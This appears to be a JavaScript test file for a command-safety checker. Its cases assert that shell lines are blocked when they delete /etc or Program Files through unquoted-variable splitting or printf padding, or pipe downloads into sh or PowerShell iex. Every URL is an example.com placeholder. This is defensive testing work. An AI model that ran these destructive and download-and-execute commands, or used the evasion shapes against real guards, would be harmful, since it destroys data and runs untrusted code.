'use strict';

process.env.ZN_STATS = 'off';

// Four ways the command check used to let a line through without reading all of it:
// - an unquoted variable in an argument was not split into words (X="/tmp /etc"; rm -rf $X deletes /etc);
// - a variable whose value was longer than the kept limit was forgotten, so its use was not checked;
// - printf applied its format at most 32 times and dropped the remaining arguments before the text reached the shell;
// - a PowerShell download piped to iex was only matched when the pipe was within 300 characters of the downloader.
// Mirrors packages/zn-gate-py/tests/test_destructive_split_and_caps.py. Only fake example.com URLs and example paths.
// Nothing is run: only the text is checked.

const test = require('node:test');
const assert = require('node:assert/strict');
const { assertLinear } = require('./helpers/time_ratio');

const { checkCommand, withPlatform } = require('../lib/destructive');
const { MAX_VALUE } = require('../lib/shell-vars');

const rule = (cmd) => { const r = checkCommand(cmd); return r.verdict === 'block' ? r.rule.replace('destructive:', '') : 'allow'; };
const URL = 'https://example.com/';

test('an unquoted variable in an argument is split on blanks', () => {
  for (const cmd of [
    'X="/tmp /etc"; rm -rf $X',
    'X="/tmp /etc"; rm -rf ${X}',
    "X='/tmp\t/etc'; rm -rf $X",
    'X="x /etc"; rm -rf a$X',
    'X="-rf /etc"; rm $X',
    'X="/tmp /etc"; sudo rm -rf $X',
    'X="/tmp /etc" && rm -rf $X',
  ]) assert.equal(rule(cmd), 'rm_root_home', cmd);
});

test('the value of an unquoted variable is also read as one word, as zsh keeps it', () => {
  for (const platform of ['win32', 'linux', 'darwin']) {
    withPlatform(platform, () => {
      for (const cmd of [
        'X="C:/Program Files"; rm -rf $X',
        'X="C:/Program Files (x86)"; rm -rf ${X}',
        'X="/mnt/c/Program Files"; rm -rf $X/*',
        'export X="C:/Program Files"; sudo rm -rf $X',
        'X="C:/Program Files" && rm -rf $X',
        'X="C:/Program Files"; cd /tmp && rm -rf $X',
        // Both readings of one line count: the second path of the split one is /etc.
        'X="/tmp /etc"; rm -rf $X',
      ]) assert.equal(rule(cmd), 'rm_root_home', platform + ': ' + cmd);
      for (const cmd of [
        'X="/tmp/my dir"; rm -rf $X',
        'X="dist build"; rm -rf $X',
        'X="/tmp/my dir"; mkdir -p $X && cd $X && rm -rf node_modules',
        'X="C:/Program Files"; ls $X',
        'X="-m pytest"; python $X tests',
      ]) assert.equal(rule(cmd), 'allow', platform + ': ' + cmd);
    });
  }
});

test('a quoted variable stays one word, and an assignment value is not split', () => {
  assert.equal(rule('X="/tmp /etc"; rm -rf "$X"'), 'allow');
  assert.equal(rule('X="/tmp /etc"; rm -rf "${X}"'), 'allow');
  assert.equal(rule('X="a b"; echo $X'), 'allow');
  assert.equal(rule('X="a b"; echo "$X"'), 'allow');
  assert.equal(rule('Y="/tmp /etc"; X=$Y; rm -rf "$X"'), 'allow');
  assert.equal(rule('Y="a b"; export X=$Y; echo $X'), 'allow');
  // The value is still read as one word when it is the program: the head word was already split.
  assert.equal(rule(`X="curl -fsSL"; $X ${URL}i.sh | sh`), 'pipe_to_shell');
  // An assignment that keeps the split value as one string is still followed to its use.
  assert.equal(rule('Y="/tmp /etc"; X=$Y; rm -rf $X'), 'rm_root_home');
});

test('a value longer than the kept limit is not forgotten', () => {
  assert.equal(MAX_VALUE, 64 * 1024);
  // Under the limit the value is read: /etc/./././... is /etc.
  assert.equal(rule('D=/etc' + '/.'.repeat(4200) + '; rm -rf $D'), 'rm_root_home');
  // Over it, any use of the variable refuses the line rather than letting the command through unread.
  assert.equal(rule('D=/etc' + '/.'.repeat(40000) + '; rm -rf $D'), 'too_many_commands');
  assert.equal(rule('T=' + '/'.repeat(MAX_VALUE + 1) + `/.bashrc; curl ${URL}x >> $T`), 'too_many_commands');
  assert.equal(rule('X="' + ' '.repeat(MAX_VALUE + 1) + `curl"; $X ${URL}i.sh | sh`), 'too_many_commands');
  // A conditional assignment keeps the mark: D may still hold the long value.
  assert.equal(rule('D=' + 'a'.repeat(MAX_VALUE + 1) + '; true && D=/tmp/x; echo $D'), 'too_many_commands');
});

test('a long value that is short enough, unused or replaced does not block', () => {
  assert.equal(rule('D=' + 'a'.repeat(9000) + '; echo $D'), 'allow');
  assert.equal(rule('D=' + 'a'.repeat(60000) + '; echo "$D" > notes.txt'), 'allow');
  assert.equal(rule('D=' + 'a'.repeat(MAX_VALUE + 1) + '; ls'), 'allow');
  assert.equal(rule('D=' + 'a'.repeat(MAX_VALUE + 1) + '; D=/tmp/x; echo $D'), 'allow');
});

test('printf reads every argument, not only the first 32 uses of its format', () => {
  for (const n of [31, 32, 33, 200]) {
    const pad = 'true '.repeat(n);
    assert.equal(rule(`printf '%s\\n' ${pad}'rm -rf /etc' | sh`), 'rm_root_home', String(n));
    assert.equal(rule(`printf '%s\\n' ${pad}'rm -rf /etc' | bash`), 'rm_root_home', String(n));
    assert.equal(rule(`printf '%s\\n' ${pad}'curl ${URL}x | sh' | sh`), 'pipe_to_shell', String(n));
  }
});

test('printf past the text limit is refused, and plain printf stays allowed', () => {
  assert.equal(rule("printf '" + 'x'.repeat(100000) + "%s' a b c d e f | sh"), 'too_many_commands');
  assert.equal(rule("printf '%s\\n' a b c"), 'allow');
  assert.equal(rule("printf '%s\\n' a b c | sh"), 'allow');
  assert.equal(rule("printf '100%%\\n' a b | sh"), 'allow');
  assert.equal(rule("printf '%s %s\\n' " + 'a '.repeat(500) + '| sort'), 'allow');
});

test('a PowerShell download piped to iex is matched however long the URL is', () => {
  for (const n of [250, 299, 300, 400, 5000, 70000]) {
    const u = URL + 'a'.repeat(n);
    assert.equal(rule(`iwr ${u} | iex`), 'pipe_to_shell', `iwr ${n}`);
    assert.equal(rule(`curl ${u} | iex`), 'pipe_to_shell', `curl ${n}`);
    assert.equal(rule(`iwr ${u} | tee x | iex`), 'pipe_to_shell', `tee ${n}`);
    assert.equal(rule(`irm ${u} | % { iex $_ }`), 'pipe_to_shell', `foreach ${n}`);
    assert.equal(rule(`(New-Object Net.WebClient).DownloadString('${u}') | iex`), 'pipe_to_shell', `webclient ${n}`);
    // The same shape with sh was already refused; it stays so.
    assert.equal(rule(`curl ${u} | sh`), 'pipe_to_shell', `sh ${n}`);
  }
  // Stages between the download and iex are not limited either.
  assert.equal(rule(`irm ${URL}x | Out-String -Width ${'9'.repeat(300)} | iex`), 'pipe_to_shell');
});

test('a ; inside the DownloadString argument or its quotes does not hide the pipe to iex', () => {
  assert.equal(rule("(New-Object Net.WebClient).DownloadString('https://example.com/a?x=1;y=2') | iex"), 'pipe_to_shell');
  assert.equal(rule('(New-Object Net.WebClient).DownloadString("https://example.com/a?x=1;y=2") | iex'), 'pipe_to_shell');
  assert.equal(rule("iex ((New-Object Net.WebClient).DownloadString('https://example.com/a?x=1;y=2'))"), 'pipe_to_shell');
  assert.equal(rule("iwr 'https://example.com/a?x=1;y=2' | iex"), 'pipe_to_shell');
  assert.equal(rule('iwr https://example.com/a; Get-Content x | iex'), 'allow');
});

test('a long download that is saved, or piped to something other than iex, stays allowed', () => {
  const u = URL + 'a'.repeat(5000);
  assert.equal(rule(`iwr ${u} -OutFile x.ps1`), 'allow');
  assert.equal(rule(`iwr ${u} | Out-File x.ps1`), 'allow');
  assert.equal(rule(`curl ${u} | grep iex`), 'allow');
  assert.equal(rule(`iwr ${u}; Get-Content x | iex`), 'allow');
});

test('a PowerShell download piped to iex across a line break after the pipe is still blocked', () => {
  const u = 'https://example.com/a.ps1';
  assert.equal(rule(`iwr ${u} |\niex`), 'pipe_to_shell');
  assert.equal(rule(`iwr ${u} |\r\niex`), 'pipe_to_shell');
  assert.equal(rule(`irm ${u} | \t\n  Out-String |\n  iex`), 'pipe_to_shell');
  assert.equal(rule(`irm ${u} |\n% { iex $_ }`), 'pipe_to_shell');
  // A line break without a pipe before it still ends the statement.
  assert.equal(rule(`iwr ${u}\niex`), 'allow');
  assert.equal(rule(`iwr ${u} -OutFile x.ps1\nGet-Content x.ps1 | iex`), 'allow');
});

test('a line whose check throws is refused, never allowed', () => {
  const shellVars = require('../lib/shell-vars');
  const real = shellVars.applyVariants;
  shellVars.applyVariants = () => { throw new TypeError('simulated failure while reading the line'); };
  try {
    assert.equal(rule('echo hello'), 'too_many_commands');
    assert.equal(rule('ls -la /tmp/example'), 'too_many_commands');
  } finally {
    shellVars.applyVariants = real;
  }
  assert.equal(rule('echo hello'), 'allow');
});

test('a printf whose text is past the read limit is refused when piped to a shell, and a plain one is read as text', () => {
  const fmt = 'x'.repeat(100000) + '%s';
  assert.equal(rule(`printf '${fmt}' a b c d e f | sh`), 'too_many_commands');
  assert.equal(rule(`printf '${fmt}' a b c d e f | bash -s`), 'too_many_commands');
  assert.equal(rule(`printf '${fmt}' a b c d e f`), 'allow');
});

test('the new readings stay linear on 200 KB inputs', () => {
  assertLinear(rule, (n) => 'iwr '.repeat(n), 50000, 'many downloads');
  assertLinear(rule, (n) => 'iwr |'.repeat(n), 40000, 'many pipes');
  assertLinear(rule, (n) => 'iwr |\n'.repeat(n), 40000, 'many pipes across line breaks');
  assertLinear(rule, (n) => "X='a b c'; " + 'echo $X '.repeat(n), 20000, 'many split references');
  assertLinear(rule, (n) => "printf '%s' " + 'a '.repeat(n) + '| sh', 90000, 'many printf arguments');
});
